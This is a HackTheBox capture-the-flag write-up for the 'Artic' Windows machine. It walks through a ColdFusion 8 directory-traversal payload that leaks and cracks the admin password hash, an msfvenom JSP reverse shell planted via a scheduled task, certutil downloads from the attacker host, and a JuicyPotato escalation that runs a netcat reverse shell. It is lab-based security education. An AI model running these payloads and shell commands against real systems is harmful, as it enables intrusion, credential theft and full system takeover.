---
title: "Artic HackTheBox Writeup: ColdFusion Exploitation and Windows Escalation"
description: >-
  Artic HackTheBox Easy Windows machine writeup covering Adobe ColdFusion 8
  Exploitation, Directory Traversal Vulnerability, Cracking Hashes, Abusing
  Scheduled Tasks - Creating malicious JSP file, with
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - artic
  - adobe-coldfusion-8-exploitation
  - directory-traversal-vulnerability
  - cracking-hashes
  - penetration-testing
  - privilege-escalation
---

# Artic

{% hint style="warning" %}
**Skills:**

* Adobe ColdFusion 8 Exploitation
* Directory Traversal Vulnerability
* Cracking Hashes
* Abusing Scheduled Tasks - Creating malicious JSP file
* Abusing SeImpersonate Privilege (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2390).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2391).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.11 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{828CC081-5D1C-4D91-8CB4-40097C21D66A}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/{218DF000-6BE5-4540-B995-FC71349B6145}.png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p135,8500,49154 10.10.10.11 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2392).png" alt=""><figcaption></figcaption></figure>

## Adobe ColdFusion 8 Exploitation (Port 8500)

We observe an administration service accessible on port 8500 that requires a username and password to connect to Adobe ColdFusion.

<figure><img src="../../../.gitbook/assets/{1CC3833D-F943-4B87-B71A-810A6E15C612}.png" alt=""><figcaption></figcaption></figure>

By searching for associated vulnerabilities in `searchsploit`, we find an operating script for a directory-crossing vulnerability.

<figure><img src="../../../.gitbook/assets/image (2394).png" alt=""><figcaption></figcaption></figure>

`searchsploit -x multiple/remote/14641.py`

This script reveals a LFI vulnerability to access the passwordlist:

<figure><img src="../../../.gitbook/assets/{9002146F-7B0B-4BC9-BF55-8A318BE79027}.png" alt=""><figcaption></figcaption></figure>

`http://10.10.10.11:8500/CFIDE/administrator/enter.cfm?locale=../../../../../../../../../../ColdFusion8/lib/password.properties%00en`

<figure><img src="../../../.gitbook/assets/{C324857D-C2B0-4828-BF53-0FD421F999DC}.png" alt=""><figcaption></figcaption></figure>

The file contains the following value for the password:

`password=2F635F6D20E3FDE0C53075A84B68FB07DCEC9B03`

<figure><img src="../../../.gitbook/assets/{26D824F1-FF54-4C1C-BADB-C652D5604BD0}.png" alt=""><figcaption></figcaption></figure>

### Cracking the Password

{% embed url="https://crackstation.net/" %}

Using CrackStation, we decipher this hash, and the password is `happyday`. We can now connect successfully.

<figure><img src="../../../.gitbook/assets/{6CF3AD95-1FD7-4BC5-899C-C130B67C7DC5}.png" alt=""><figcaption></figcaption></figure>

### Creating a Malware Planned Task

<figure><img src="../../../.gitbook/assets/{B28D3324-1AF6-4F19-AFF5-0136AE377EBA}.png" alt=""><figcaption></figcaption></figure>

In the scheduled task section, we will create a new task to save a malicious file in the `C:/ColdFusion8/wwwroot/CFIDE` directory, to which we have read/write rights.

<figure><img src="../../../.gitbook/assets/{0BAF15D5-5336-43E6-9C82-BD77E829DD05}.png" alt="" width="563"><figcaption></figcaption></figure>

**JSP File Creation:** Since the server can interpret JSP files, we will generate a JSP shell with `msfvenom`:

<figure><img src="../../../.gitbook/assets/image (2395).png" alt="" width="375"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2396).png" alt=""><figcaption></figcaption></figure>

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.10 LPORT=443 -f raw > shell.jsp
```

**Add a New Task:** We set up the planned task to run this malicious file.

<figure><img src="../../../.gitbook/assets/{0DBCE25D-C0E3-4281-8ED7-B7073989C3C1}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2399).png" alt="" width="563"><figcaption></figcaption></figure>

/_/_ HTTP server to Transfer File:/_/_ To transfer the JSP file, we launch an HTTP server on our machine:

```bash
python3 -m http.server 80
```

<figure><img src="../../../.gitbook/assets/{725CDDFC-ED0B-43B4-B444-789DEE05DE54}.png" alt=""><figcaption></figcaption></figure>

**Scope Listening and Execution:** We listen to port 443 to receive the shell reverse and then execute the planned task at `/CFIDE/`:

```bash
rlwrap nc -nvlp 443
```

<figure><img src="../../../.gitbook/assets/image (2400).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2401).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2402).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Abusing SeImpersonatePrivilege:

We found that the user has the `SeImpersonatePrivilege` privilege, making him vulnerable to certain privilege enhancement techniques. The command below confirms the presence of this privilege:

```bash
whoami /priv
```

<figure><img src="../../../.gitbook/assets/image (1145).png" alt=""><figcaption></figcaption></figure>

To exploit this vulnerability, we will use **JuicyPotato**, a well-known tool to abuse this privilege in the Windows context.

**Download Required Tools**

{% embed url="https://github.com/ohpe/juicy-potato/releases/tag/v0.1" %}

{% embed url="https://eternallybored.org/misc/netcat/" %}

**Starting an HTTP server** on our attack machine to serve files:

```bash
python3 -m http.server 8080
```

**Transfer files to the target machine** using `certutil`:

```powershell
certutil.exe -f -urlcache -split http://10.10.14.10:8080/JP.exe
certutil.exe -f -urlcache -split http://10.10.14.10:8080/nc64.exe
```

<figure><img src="../../../.gitbook/assets/{7A5EA247-6705-4AE6-9179-CC05D7C19D62}.png" alt=""><figcaption></figcaption></figure>

**Execution of JuicyPotato for the Escalation Privilege**

We will now run JuicyPotato to get a privileged session. The following command launches JuicyPotato, which runs `cmd.exe` with high privileges and initiates a connection to our attack machine via Netcat:

```powershell
./JP.exe -t * -l 1337 -p C:/Windows/System32/cmd.exe -a "/c C:/Windows/Temp/privesc/nc.exe -e cmd 10.10.14.10 1234"
```

**Login to High Session**

To intercept the connection, we listen to port 1234:

```bash
rlwrap nc -nvlp 1234
```

<figure><img src="../../../.gitbook/assets/image (1146).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1147).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{331DA03E-2FE6-4869-BA88-2B442360EB86}.png" alt="" width="525"><figcaption></figcaption></figure>
